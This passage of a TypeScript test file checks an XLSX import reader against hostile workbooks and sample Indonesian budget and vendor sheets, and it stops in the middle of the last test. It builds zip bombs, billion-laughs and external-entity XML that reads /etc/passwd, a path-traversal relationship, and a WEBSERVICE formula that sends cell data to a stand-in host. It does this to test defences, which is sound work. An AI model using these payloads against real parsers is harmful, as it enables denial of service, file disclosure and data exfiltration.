/**
 * Swarm 1.3.7 group G row G-3b: the XLSX reader of `studio_data_import` (spec G 3.2 lines 130, 135-136; register rev 2
 * section 5 row 20) and controller decision C104 (an unchanged re-import records its own `meta_import` row and token).
 *
 * Named negatives, written first and shown failing before the reader was wired (implementation/g_3b_import_xlsx.md):
 *   R-G4: g3b_zip_bomb_ratio, g3b_zip_bomb_uncompressed, g3b_zip_bomb_lying_entry, g3b_doctype_refused,
 *         g3b_markup_declaration_refused, g3b_undefined_entity_refused, g3b_encrypted_refused
 *   R-G5: g3b_formula_never_evaluated
 *
 * The owner's real sources are Excel vendor lists and BOQ/RAB sheets with merged headers and Indonesian number formats;
 * the fixtures below are built in that shape (title row, two-level merged header, section rows, Rp text, formulas).
 *
 * Runs under bun (`bun test`). Fixtures live in the OS temp folder only.
 */
import { afterAll, describe, expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { deflateSync, strToU8 } from "fflate"
import { DataStoreHost } from "../../src/data-store/data-host.ts"
import type { MissionPathDeps } from "../../src/data-store/data-path.ts"
import { importData, type ImportDeps } from "../../src/data-store/import-core.ts"
import { readTable, IMPORT_CAPS, type ImportTable, type ReadCaps } from "../../src/data-store/import-readers.ts"
import { isDateFormatCode, serialToIso } from "../../src/data-store/import-xlsx.ts"
import { applySystemMigrations } from "../../src/data-store/system-migrations.ts"
import type { DataImportInput } from "../../src/data-store/types.ts"
import { ProjectDataCollection } from "../../src/data-store/data-collection.ts"
import { rowDataCollection, rowDispatchedAt } from "../../src/store/mission/output-gate.ts"
import { StoreError } from "../../src/store/errors.ts"
import { SqliteStudioStore } from "../../src/store/index.ts"
import type { StoreTx } from "../../src/store/types.ts"
import type { MissionWriteOptions, RowPatch } from "../../src/store/mission/types.ts"

const BASE = realpathSync(mkdtempSync(join(tmpdir(), "g3b-")))
afterAll(() => rmSync(BASE, { recursive: true, force: true }))
const M = "2026-11-24_g3b"
const AT = "2026-11-24T10:00:00.000Z"
const MiB = 1024 * 1024

// ---- a small, honest ZIP writer (directory sizes can be forged on purpose) ----

interface ZipPart {
  name: string
  /** Bytes as stored in the archive (already deflated for method 8). */
  data: Uint8Array
  method: 0 | 8
  /** Declared uncompressed size. */
  size: number
  flags?: number
}

function le(n: number, w: 2 | 4): number[] {
  const out: number[] = []
  for (let i = 0; i < w; i++) out.push(Math.floor(n / 2 ** (8 * i)) & 0xff)
  return out
}

function zip(parts: ZipPart[]): Uint8Array {
  const central: number[][] = []
  let offset = 0
  const pieces: Uint8Array[] = []
  for (const p of parts) {
    const name = strToU8(p.name)
    const local = [...le(0x04034b50, 4), ...le(20, 2), ...le(p.flags ?? 0, 2), ...le(p.method, 2), 0, 0, 0, 0, 0, 0, 0, 0, ...le(p.data.length, 4), ...le(p.size, 4), ...le(name.length, 2), 0, 0]
    pieces.push(new Uint8Array(local), name, p.data)
    central.push([...le(0x02014b50, 4), 20, 0, ...le(20, 2), ...le(p.flags ?? 0, 2), ...le(p.method, 2), 0, 0, 0, 0, 0, 0, 0, 0, ...le(p.data.length, 4), ...le(p.size, 4), ...le(name.length, 2), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...le(offset, 4), ...Array.from(name)])
    offset += local.length + name.length + p.data.length
  }
  const cd = central.flat()
  const eocd = [...le(0x06054b50, 4), 0, 0, 0, 0, ...le(parts.length, 2), ...le(parts.length, 2), ...le(cd.length, 4), ...le(offset, 4), 0, 0]
  pieces.push(new Uint8Array(cd), new Uint8Array(eocd))
  const total = pieces.reduce((s, x) => s + x.length, 0)
  const out = new Uint8Array(total)
  let k = 0
  for (const x of pieces) {
    out.set(x, k)
    k += x.length
  }
  return out
}

const deflated = (name: string, body: string | Uint8Array, forge: Partial<Pick<ZipPart, "size" | "flags">> = {}): ZipPart => {
  const raw = typeof body === "string" ? strToU8(body) : body
  return { name, data: deflateSync(raw, { level: 6 }), method: 8, size: forge.size ?? raw.length, flags: forge.flags }
}

// ---- workbook builder ----

const NS = `xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"`
const REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"

interface SheetSpec {
  name: string
  xml: string
  hidden?: boolean
}

const esc = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;")

/** A worksheet part: rows and merged ranges. */
function sheetXml(rows: string, merges: string[] = []): string {
  const m = merges.length ? `<mergeCells count="${merges.length}">${merges.map((r) => `<mergeCell ref="${r}"/>`).join("")}</mergeCells>` : ""
  return `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<worksheet ${NS}><dimension ref="A1"/><sheetData>${rows}</sheetData>${m}<pageMargins left="0.7" right="0.7" top="0.75" bottom="0.75" header="0.3" footer="0.3"/></worksheet>`
}

/** Cells: shared string, number (optional style), inline string, formula. */
const S = (ref: string, i: number, st?: number) => `<c r="${ref}" t="s"${st !== undefined ? ` s="${st}"` : ""}><v>${i}</v></c>`
const N = (ref: string, v: string | number, st?: number) => `<c r="${ref}"${st !== undefined ? ` s="${st}"` : ""}><v>${v}</v></c>`
const IS = (ref: string, t: string) => `<c r="${ref}" t="inlineStr"><is><t xml:space="preserve">${esc(t)}</t></is></c>`
const F = (ref: string, f: string, v?: string, t?: string) => `<c r="${ref}"${t ? ` t="${t}"` : ""}><f>${esc(f)}</f>${v === undefined ? "" : `<v>${v}</v>`}</c>`
const ROW = (r: number, ...cells: string[]) => `<row r="${r}">${cells.join("")}</row>`

/** cellXfs: 0 General, 1 #,##0 (3), 2 date (14), 3 dd/mm/yyyy hh:mm, 4 "Rp" #.##0,00, 5 [$-421]dd mmmm yyyy, 6 0.0"m" */
const STYLES = `<?xml version="1.0" encoding="UTF-8"?><styleSheet ${NS}><numFmts count="4"><numFmt numFmtId="164" formatCode="dd/mm/yyyy hh:mm"/><numFmt numFmtId="165" formatCode="&quot;Rp&quot;\\ #.##0,00"/><numFmt numFmtId="166" formatCode="[$-421]dd\\ mmmm\\ yyyy"/><numFmt numFmtId="167" formatCode="0.0&quot;m&quot;"/></numFmts><cellStyleXfs count="1"><xf numFmtId="14"/></cellStyleXfs><cellXfs count="7"><xf numFmtId="0"/><xf numFmtId="3"/><xf numFmtId="14"/><xf numFmtId="164"/><xf numFmtId="165"/><xf numFmtId="166"/><xf numFmtId="167"/></cellXfs></styleSheet>`

function sharedXml(strings: string[]): string {
  return `<?xml version="1.0" encoding="UTF-8"?><sst ${NS} count="${strings.length}" uniqueCount="${strings.length}">${strings.map((s) => `<si><t xml:space="preserve">${esc(s)}</t></si>`).join("")}</sst>`
}

interface BookSpec {
  sheets: SheetSpec[]
  shared?: string[]
  /** Raw sharedStrings.xml (overrides `shared`). */
  sharedRaw?: string
  styles?: string
  date1904?: boolean
  workbookRaw?: string
  /** Replace or forge parts by name. */
  override?: (parts: ZipPart[]) => ZipPart[]
}

function book(o: BookSpec): Uint8Array {
  const wbSheets = o.sheets.map((s, i) => `<sheet name="${esc(s.name)}" sheetId="${i + 1}"${s.hidden ? ` state="hidden"` : ""} r:id="rId${i + 1}"/>`).join("")
  const workbook = o.workbookRaw ?? `<?xml version="1.0" encoding="UTF-8"?><workbook ${NS}><workbookPr${o.date1904 ? ` date1904="1"` : ""}/><sheets>${wbSheets}</sheets></workbook>`
  const n = o.sheets.length
  const wbRels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${o.sheets
    .map((_, i) => `<Relationship Id="rId${i + 1}" Type="${REL}/worksheet" Target="worksheets/sheet${i + 1}.xml"/>`)
    .join("")}<Relationship Id="rId${n + 1}" Type="${REL}/sharedStrings" Target="sharedStrings.xml"/><Relationship Id="rId${n + 2}" Type="${REL}/styles" Target="styles.xml"/></Relationships>`
  const pkgRels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}/officeDocument" Target="xl/workbook.xml"/></Relationships>`
  let parts: ZipPart[] = [
    deflated("[Content_Types].xml", `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`),
    deflated("_rels/.rels", pkgRels),
    deflated("xl/workbook.xml", workbook),
    deflated("xl/_rels/workbook.xml.rels", wbRels),
    deflated("xl/sharedStrings.xml", o.sharedRaw ?? sharedXml(o.shared ?? [])),
    deflated("xl/styles.xml", o.styles ?? STYLES),
    ...o.sheets.map((s, i) => deflated(`xl/worksheets/sheet${i + 1}.xml`, s.xml)),
  ]
  if (o.override) parts = o.override(parts)
  return zip(parts)
}

// ---- the owner-shaped sheets ----

/** A RAB / BOQ sheet: title row, two-level merged header on rows 3-4, a merged section row, Rp text, formulas. */
function rabBook(): Uint8Array {
  const shared = ["RENCANA ANGGARAN BIAYA", "No", "Uraian Pekerjaan", "Vol", "Sat", "Harga Satuan (Rp)", "Material", "Upah", "Jumlah\n(Rp)", "A", "PEKERJAAN PERSIAPAN", "Pembersihan lokasi", "m²", "Pengukuran & bouwplank", "m'", "Rp 7.500,50"]
  const rows = [
    ROW(1, S("A1", 0)),
    ROW(3, S("A3", 1), S("B3", 2), S("C3", 3), S("D3", 4), S("E3", 5), S("G3", 8)),
    ROW(4, S("E4", 6), S("F4", 7)),
    ROW(5, S("A5", 9), S("B5", 10)),
    ROW(6, N("A6", 1), S("B6", 11), N("C6", 150), S("D6", 12), N("E6", 12500, 1), S("F6", 15), F("G6", "C6*(E6+7500.5)", "3000075", undefined)),
    ROW(7, N("A7", 2), S("B7", 13), N("C7", "45.5"), S("D7", 14), N("E7", "1234567.89", 4), IS("F7", "1.250.000,00"), F("G7", "ROUND(C7*E7,0)")),
    // an empty styled cell row (as Excel writes it) is skipped
    `<row r="8"><c r="A8" s="1"/><c r="B8" s="1" t="n"></c></row>`,
  ].join("")
  return book({ sheets: [{ name: "RAB", xml: sheetXml(rows, ["A1:G1", "A3:A4", "B3:B4", "C3:C4", "D3:D4", "E3:F3", "G3:G4", "B5:G5"]) }], shared })
}

/** A vendor list: a hidden first sheet, dates, booleans, errors, rich text, escapes, a header with a line break. */
function vendorBook(o: { date1904?: boolean } = {}): Uint8Array {
  const shared = ["Nama\nVendor", "Kota", "Terdaftar", "Aktif", "Nilai", "PT Alfa", "Jakarta", "PT Beta & Co", "Bandung"]
  const rich = `<si><r><t>PT </t></r><r><rPr><b/></rPr><t>Gamma</t></r><rPh sb="0" eb="1"><t>ガンマ</t></rPh></si>`
  const sharedRaw = `<?xml version="1.0"?><sst ${NS}>${shared.map((s) => `<si><t>${esc(s)}</t></si>`).join("")}${rich}<si><t>Line_x000D_break</t></si></sst>`
  const rows = [
    ROW(1, S("A1", 0), S("B1", 1), S("C1", 2), S("D1", 3), S("E1", 4)),
    ROW(2, S("A2", 5), S("B2", 6), N("C2", 46350, 2), `<c r="D2" t="b"><v>1</v></c>`, N("E2", "12.5", 6)),
    ROW(3, S("A3", 7), S("B3", 8), N("C3", "46350.5625", 3), `<c r="D3" t="b"><v>0</v></c>`, `<c r="E3" t="e"><v>#N/A</v></c>`),
    ROW(4, S("A4", 9), S("B4", 10), N("C4", 46350, 5), `<c r="D4" t="str"><f>IF(1,"ya","")</f><v>ya</v></c>`, N("E4", "1E-3")),
  ].join("")
  const hidden = sheetXml(ROW(1, IS("A1", "secret")))
  return book({ sheets: [{ name: "Hidden", xml: hidden, hidden: true }, { name: "Vendor List", xml: sheetXml(rows) }], sharedRaw, date1904: o.date1904 })
}

// ---- reader-level helpers ----

const OPTS = { format: "xlsx" as const, encoding: "utf-8" as const, headerRow: 1, tableIndex: 1, jsonPointer: "" }
function read(bytes: Uint8Array, o: { sheet?: string; headerRow?: number } = {}, caps: ReadCaps = IMPORT_CAPS): ImportTable {
  return readTable(bytes, { ...OPTS, ...o }, caps)
}
function errorOf(fn: () => unknown): { code?: string; details?: Record<string, unknown>; message?: string } {
  try {
    fn()
  } catch (e) {
    return e as never
  }
  return {}
}
async function errorOfAsync(fn: () => Promise<unknown>): Promise<{ code?: string; details?: Record<string, unknown>; message?: string }> {
  try {
    await fn()
  } catch (e) {
    return e as never
  }
  return {}
}

// ---- tool-level fixture (as G-3a's) ----

let fxN = 0
interface Fx {
  proj: string
  host: DataStoreHost
  deps: MissionPathDeps
  logs: { level: string; context: Record<string, unknown> }[]
  imp: (i: Partial<DataImportInput> & { path: string }, extra?: Partial<ImportDeps>) => ReturnType<typeof importData>
  q: <R = Record<string, unknown>>(sql: string, p?: (string | number)[]) => R[]
  write: (rel: string, body: string | Uint8Array) => string
}

async function fixture(mission = M, root?: string, proj?: string): Promise<Fx> {
  const r = root ?? join(BASE, `t${++fxN}`)
  const p = proj ?? join(r, "proj")
  mkdirSync(p, { recursive: true })
  const deps: MissionPathDeps = { projectDirOf: () => p, fileRoot: r }
  const host = new DataStoreHost()
  host.openMission(mission, deps, { create: true })
  host.readMission(mission, deps, (db) => applySystemMigrations(db, { release: "1.3.7-test", now: () => 1_764_000_000_000 }))
  await host.writeMission(mission, deps, (db) => {
    db.run(`INSERT INTO "meta_source" ("id", "path", "sha256", "register_line", "status", "mission", "mission_row", "created_at", "updated_at") VALUES ('SRC-013', 'sources/SRC-013.xlsx', ?, 3, 'active', ?, NULL, ?, ?)`, [
      "b".repeat(64),
      mission,
      AT,
      AT,
    ])
  })
  const logs: Fx["logs"] = []
  const imp: Fx["imp"] = (i, extra = {}) =>
    importData({ mission, row: "S1-3", source: "SRC-013", dataset: "vendor_list", ...i } as DataImportInput, {
      host,
      paths: deps,
      now: () => new Date(AT),
      log: (level, _s, _e, context) => logs.push({ level, context }),
      ...extra,
    })
  const q: Fx["q"] = (sql, prm = []) => host.readMission(mission, deps, (db) => db.all(sql, prm)) as never
  const write = (rel: string, body: string | Uint8Array) => {
    const f = join(p, rel)
    mkdirSync(join(f, ".."), { recursive: true })
    writeFileSync(f, body)
    return f
  }
  return { proj: p, host, deps, logs, imp, q, write }
}

const count = (fx: Fx, table: string, where = "1") => fx.q<{ n: number }>(`SELECT count(*) AS n FROM "${table}" WHERE ${where}`)[0]!.n
const srcTables = (fx: Fx) => fx.q<{ name: string }>(`SELECT name FROM sqlite_master WHERE type = 'table' AND name GLOB 'src_*'`).map((r) => r.name)

// =================================================================================================================
describe("G-3b R-G4 hostile workbooks (named negatives)", () => {
  test("g3b_zip_bomb_ratio: 20 MiB of zeros in a few KiB is refused from the directory, before inflating", async () => {
    const fx = await fixture()
    const bomb = book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], override: (ps) => [...ps, deflated("xl/media/pad.bin", new Uint8Array(20 * MiB))] })
    expect(bomb.length).toBeLessThan(200 * 1024)
    fx.write("bomb.xlsx", bomb)
    const e = await errorOfAsync(() => fx.imp({ path: "bomb.xlsx" }))
    expect(e.code).toBe("DATA_IMPORT_TOO_LARGE")
    expect(e.details?.limit).toBe("xlsx-ratio")
    expect(srcTables(fx)).toEqual([])
    expect(count(fx, "meta_import")).toBe(0)
    fx.host.closeAll()
  })

  test("g3b_zip_bomb_uncompressed: a directory declaring more than 200 MiB in all is refused before inflating", () => {
    // 2.5 MiB of incompressible bytes declared as 201 MiB: ratio about 80 (under 100), total over the cap
    const noise = new Uint8Array(2.5 * MiB)
    let x = 12345
    for (let i = 0; i < noise.length; i++) noise[i] = (x = (x * 1103515245 + 12345) >>> 0) >>> 24
    const big = book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], override: (ps) => [...ps, { name: "xl/media/a.bin", data: noise, method: 8, size: 201 * MiB }] })
    const e = errorOf(() => read(big))
    expect(e.code).toBe("DATA_IMPORT_TOO_LARGE")
    expect(e.details?.limit).toBe("xlsx-uncompressed")
    expect(e.details?.max).toBe(200 * MiB)
  })

  test("g3b_zip_bomb_lying_entry: a sheet that inflates past its declared size is stopped mid-stream", () => {
    const rows = ROW(1, IS("A1", "Nama")) + Array.from({ length: 2000 }, (_, i) => ROW(i + 2, IS(`A${i + 2}`, "x".repeat(4000)))).join("")
    const liar = book({
      sheets: [{ name: "S", xml: sheetXml("") }],
      override: (ps) => ps.map((p) => (p.name === "xl/worksheets/sheet1.xml" ? deflated(p.name, sheetXml(rows), { size: 4096 }) : p)),
    })
    const e = errorOf(() => read(liar))
    expect(e.code).toBe("DATA_IMPORT_TOO_LARGE")
    expect(e.details?.limit).toBe("xlsx-entry")
    expect(e.details?.declared).toBe(4096)
  })

  test("g3b_doctype_refused: a DOCTYPE (billion laughs) in shared strings, sheet or workbook is refused", () => {
    const laughs = `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><sst ${NS}><si><t>&lol2;</t></si></sst>`
    const a = errorOf(() => read(book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, S("A1", 0))) }], sharedRaw: laughs })))
    expect([a.code, a.details?.reason, a.details?.part]).toEqual(["DATA_IMPORT_FORMAT", "doctype", "xl/sharedStrings.xml"])
    const inSheet = sheetXml(ROW(1, IS("A1", "x"))).replace("<worksheet", `<!doctype worksheet SYSTEM "file:///etc/passwd"><worksheet`)
    const b = errorOf(() => read(book({ sheets: [{ name: "S", xml: inSheet }] })))
    expect([b.code, b.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "doctype"])
    const wb = `<?xml version="1.0"?><!DOCTYPE workbook [<!ENTITY x SYSTEM "http://example.invalid/x">]><workbook ${NS}><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets></workbook>`
    const c = errorOf(() => read(book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], workbookRaw: wb })))
    expect([c.code, c.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "doctype"])
  })

  test("g3b_markup_declaration_refused: an ENTITY declaration without DOCTYPE is refused", () => {
    const sst = `<?xml version="1.0"?><sst ${NS}><!ENTITY x "y"><si><t>a</t></si></sst>`
    const e = errorOf(() => read(book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, S("A1", 0))) }], sharedRaw: sst })))
    expect([e.code, e.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "doctype"])
  })

  test("g3b_undefined_entity_refused: an entity XML does not define is never expanded", () => {
    const sst = `<?xml version="1.0"?><sst ${NS}><si><t>&lol9;</t></si></sst>`
    const e = errorOf(() => read(book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, S("A1", 0))) }], sharedRaw: sst })))
    expect([e.code, e.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "xlsx-xml"])
  })

  test("g3b_encrypted_refused: a password-protected workbook, an encrypted ZIP entry; an old .xls is not-xlsx", () => {
    const cfb = new Uint8Array(4096)
    cfb.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1])
    const name = "EncryptedPackage"
    for (let i = 0; i < name.length; i++) cfb[1024 + i * 2] = name.charCodeAt(i)
    const a = errorOf(() => read(cfb))
    expect([a.code, a.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "encrypted"])
    const zipCrypto = book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], override: (ps) => ps.map((p) => (p.name.endsWith("sheet1.xml") ? { ...p, flags: 1 } : p)) })
    const b = errorOf(() => read(zipCrypto))
    expect([b.code, b.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "encrypted"])
    const xls = new Uint8Array(4096)
    xls.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1])
    expect(errorOf(() => read(xls)).details?.reason).toBe("not-xlsx")
    expect(errorOf(() => read(strToU8("Vendor,Kota\nA,B\n"))).details?.reason).toBe("not-xlsx")
  })

  test("other hostile shapes: a relationship pointing outside the archive, duplicate entry names, a damaged stream", () => {
    const out = book({
      sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }],
      override: (ps) =>
        ps.map((p) =>
          p.name === "xl/_rels/workbook.xml.rels" ? deflated(p.name, `<Relationships xmlns="x"><Relationship Id="rId1" Type="${REL}/worksheet" Target="../../../etc/passwd"/></Relationships>`) : p,
        ),
    })
    expect(errorOf(() => read(out)).details?.reason).toBe("xlsx-zip")
    const dup = book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], override: (ps) => [...ps, deflated("XL/Workbook.xml", "<x/>")] })
    expect(errorOf(() => read(dup)).details?.reason).toBe("xlsx-zip")
    const broken = book({ sheets: [{ name: "S", xml: sheetXml(ROW(1, IS("A1", "x"))) }], override: (ps) => ps.map((p) => (p.name.endsWith("sheet1.xml") ? { ...p, data: p.data.slice(0, 5) } : p)) })
    expect(errorOf(() => read(broken)).code).toBe("DATA_IMPORT_FORMAT")
  })
})

describe("G-3b R-G5 formula cells", () => {
  test("g3b_formula_never_evaluated: the cached value is stored, a formula without one is empty, both counted", async () => {
    const fx = await fixture()
    const rows = [
      ROW(1, IS("A1", "Item"), IS("B1", "Nilai")),
      // cached value deliberately not what the formula computes: proves the cache is taken, nothing evaluated
      ROW(2, IS("A2", "satu"), F("B2", "1+1", "5")),
      ROW(3, IS("A3", "web"), F("B3", 'WEBSERVICE("http://example.invalid/?q="&A3)')),
      ROW(4, IS("A4", "teks"), F("B4", 'CONCAT("=","CMD")', "=CMD", "str")),
      ROW(5, IS("A5", "=HYPERLINK(\"http://example.invalid\",\"klik\")"), N("B5", 7)),
    ].join("")
    fx.write("f.xlsx", book({ sheets: [{ name: "S", xml: sheetXml(rows) }] }))
    const r = await fx.imp({ path: "f.xlsx", dataset: "formula_list" })
    expect(r.rows).toBe(4)
    expect(fx.q(`SELECT item, nilai FROM src_src013_formula_list ORDER BY source_row`)).toEqual([
      { item: "satu", nilai: "5" },
      { item: "web", nilai: null },
      { item: "teks", nilai: "=CMD" },
      { item: '=HYPERLINK("http://example.invalid","klik")', nilai: "7" },
    ])
    expect(r.sentence).toContain("3 sel rumus")
    expect(r.sentence).toContain("1 tanpa nilai tersimpan")
    const info = fx.logs.find((l) => l.level === "info")!
    expect(info.context).toMatchObject({ formulas: 3, formulasWithoutValue: 1 })
    fx.host.closeAll()
  })
})

describe("G-3b owner-shaped sheets (BOQ/RAB, vendor list)", () => {
  test("RAB: two-level merged header, title not a prefix, section rows as read, Indonesian numbers kept as written", async () => {
    const t = read(rabBook(), { headerRow: 4 })
    expect(t.header).toEqual(["No", "Uraian Pekerjaan", "Vol", "Sat", "Harga Satuan (Rp) / Material", "Harga Satuan (Rp) / Upah", "Jumlah (Rp)"])
    expect(t.rows).toEqual([
      { sourceRow: 5, cells: ["A", "PEKERJAAN PERSIAPAN", null, null, null, null, null] },
      { sourceRow: 6, cells: ["1", "Pembersihan lokasi", "150", "m²", "12500", "Rp 7.500,50", "3000075"] },
      { sourceRow: 7, cells: ["2", "Pengukuran & bouwplank", "45.5", "m'", "1234567.89", "1.250.000,00", null] },
    ])
    expect(t.formulas).toEqual({ count: 2, withoutValue: 1 })
    expect(t.sheet).toBe("RAB")

    const fx = await fixture()
    fx.write("RAB Gedung B.xlsx", rabBook())
    const r = await fx.imp({ path: "RAB Gedung B.xlsx", dataset: "rab_gedung_b", headerRow: 4 })
    expect(r.columns.map((c) => c.name)).toEqual(["no", "uraian_pekerjaan", "vol", "sat", "harga_satuan_rp_material", "harga_satuan_rp_upah", "jumlah_rp"])
    expect(r.rows).toBe(3)
    expect(fx.q(`SELECT source_label FROM meta_column WHERE dataset = 'rab_gedung_b' ORDER BY position`).map((x) => (x as { source_label: string }).source_label)).toContain("Harga Satuan (Rp) / Material")
    expect(fx.q(`SELECT format FROM meta_dataset WHERE name = 'rab_gedung_b'`)).toEqual([{ format: "xlsx" }])
    expect(r.evidence).toBe("data:import:I-000001")
    fx.host.closeAll()
  })

  test("RAB with headerRow 1: the title alone is the header, so the wide rows are refused row-too-wide", () => {
    const e = errorOf(() => read(rabBook()))
    expect([e.code, e.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "row-too-wide"])
  })

  test("vendor list: first visible sheet by default; dates, booleans, errors, rich text, escapes, header line break", () => {
    const t = read(vendorBook())
    expect(t.sheet).toBe("Vendor List")
    expect(t.header).toEqual(["Nama Vendor", "Kota", "Terdaftar", "Aktif", "Nilai"])
    expect(t.rows).toEqual([
      { sourceRow: 2, cells: ["PT Alfa", "Jakarta", "2026-11-24", "TRUE", "12.5"] },
      { sourceRow: 3, cells: ["PT Beta & Co", "Bandung", "2026-11-24T13:30:00", "FALSE", "#N/A"] },
      { sourceRow: 4, cells: ["PT Gamma", "Line\rbreak", "2026-11-24", "ya", "1E-3"] },
    ])
    expect(t.formulas).toEqual({ count: 1, withoutValue: 0 })
  })

  test("vendor list in the 1904 date system; sheet chosen by name, case-insensitively, hidden sheets too", () => {
    expect(read(vendorBook({ date1904: true })).rows[0]!.cells[2]).toBe("2030-11-25")
    expect(read(vendorBook(), { sheet: "vendor list" }).sheet).toBe("Vendor List")
    expect(read(vendorBook(), { sheet: "Hidden" }).header).toEqual(["secret"])
    const e = errorOf(() => read(vendorBook(), { sheet: "Daftar" }))
    expect([e.code, e.details?.reason, e.details?.sheets]).toEqual(["DATA_IMPORT_FORMAT", "sheet-not-found", 2])
    expect(e.details?.sheetNames).toEqual(["Hidden", "Vendor List"])
  })

  test("caps while reading: rows, columns and cell bytes; a header row with nothing on it is no-header", () => {
    const small: ReadCaps = { rows: 2, columns: 3, cellBytes: 10 }
    expect(errorOf(() => read(vendorBook(), {}, { ...small, columns: 200, cellBytes: 1000 })).details?.limit).toBe("rows")
    expect(errorOf(() => read(vendorBook(), {}, { ...small, rows: 100, cellBytes: 1000 })).details?.limit).toBe("columns")
    expect(errorOf(() => read(vendorBook(), {}, { ...small, rows: 100, columns: 200 })).details?.limit).toBe("cell")
    expect(errorOf(() => read(vendorBook(), { headerRow: 9 })).details?.reason).toBe("no-header")
  })

  test("format helpers: date number formats and serials", () => {
    expect(["dd/mm/yyyy", "[$-421]dd mmmm yyyy", "h:mm", "yyyy-mm-dd hh:mm:ss"].map(isDateFormatCode)).toEqual([true, true, true, true])
    expect(['"Rp"\\ #.##0,00', '0.0"m"', "#,##0", "General", "0.00E+00", "[Red]#,##0;-#,##0"].map(isDateFormatCode)).toEqual([false, false, false, false, false, false])
    expect([serialToIso("1", false), serialToIso("59", false), serialToIso("60", false), serialToIso("61", false), serialToIso("0.5", false), serialToIso("-1", false)]).toEqual([
      "1900-01-01",
      "1900-02-28",
      "60",
      "1900-03-01",
      "12:00:00",
      "-1",
    ])
  })

  test("sheet applies to XLSX only", async () => {
    const fx = await fixture()
    fx.write("v.csv", "a,b\n1,2\n")
    const e = await errorOfAsync(() => fx.imp({ path: "v.csv", sheet: "S" }))
    expect([e.code, e.details?.reason]).toEqual(["DATA_IMPORT_FORMAT", "input"])
    fx.host.closeAll()
  })
})

// =================================================================================================================
describe("G-3b C104: an unchanged re-import records its own meta_import row and token", () => {
  test("same bytes again: no data rows, one meta_import row (rows 0, this mission and row), its own token", async () => {
    const fx = await fixture()
    fx.write("RAB.xlsx", rabBook())
    const a = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 4 })
    expect(a.importId).toBe("I-000001")
    const again = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 4, row: "S2-1" })
    expect(again.unchanged).toBe(true)
    expect(again.importId).toBe("I-000002")
    expect(again.evidence).toBe("data:import:I-000002")
    expect(again.rows).toBe(3)
    expect(again.columns.length).toBe(7)
    expect(again.dataLog).toBe("data-log: import data:import:I-000002 src_src013_rab | reuses I-000001, unchanged, 3 rows, 7 columns | sources SRC-013 | 2026-11-24_g3b/S2-1")
    expect(again.sentence).toContain("I-000001")
    expect(again.sentence).toContain("I-000002")
    expect(count(fx, "src_src013_rab")).toBe(3)
    expect(fx.q(`SELECT id, rows, mission, mission_row, file_sha256 = (SELECT file_sha256 FROM meta_import WHERE id = 'I-000001') AS same FROM meta_import ORDER BY id`)).toEqual([
      { id: "I-000001", rows: 3, mission: M, mission_row: "S1-3", same: 1 },
      { id: "I-000002", rows: 0, mission: M, mission_row: "S2-1", same: 1 },
    ])
    // a third unchanged import still points to the import that holds the rows
    const third = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 4, row: "S2-2" })
    expect(third.importId).toBe("I-000003")
    expect(third.dataLog).toContain("reuses I-000001, unchanged, 3 rows")
    // a changed file is a real import again; rows only ever added
    fx.write("RAB.xlsx", vendorBook())
    const changed = await fx.imp({ path: "RAB.xlsx", dataset: "rab", row: "S2-3" })
    expect([changed.unchanged, changed.importId, changed.obsoleted]).toEqual([false, "I-000004", 3])
    expect(count(fx, "src_src013_rab")).toBe(6)
    fx.host.closeAll()
  })

  // G-FIX1 (C115, 5b-I1): the unchanged check keys on sha256 AND the sheet; another sheet of the same bytes is new data.
  test("same bytes, another sheet: a real import of that sheet's rows; the same sheet again is unchanged", async () => {
    const fx = await fixture()
    const sheet = (...names: string[]) => sheetXml([ROW(1, IS("A1", "nama")), ...names.map((n, i) => ROW(i + 2, IS(`A${i + 2}`, n)))].join(""))
    fx.write("two.xlsx", book({ sheets: [{ name: "Barang", xml: sheet("Kamera", "NVR") }, { name: "Jasa", xml: sheet("Instalasi", "Pelatihan", "Garansi") }] }))
    const a = await fx.imp({ path: "two.xlsx", dataset: "item_list" })
    expect([a.unchanged, a.importId, a.rows]).toEqual([false, "I-000001", 2])
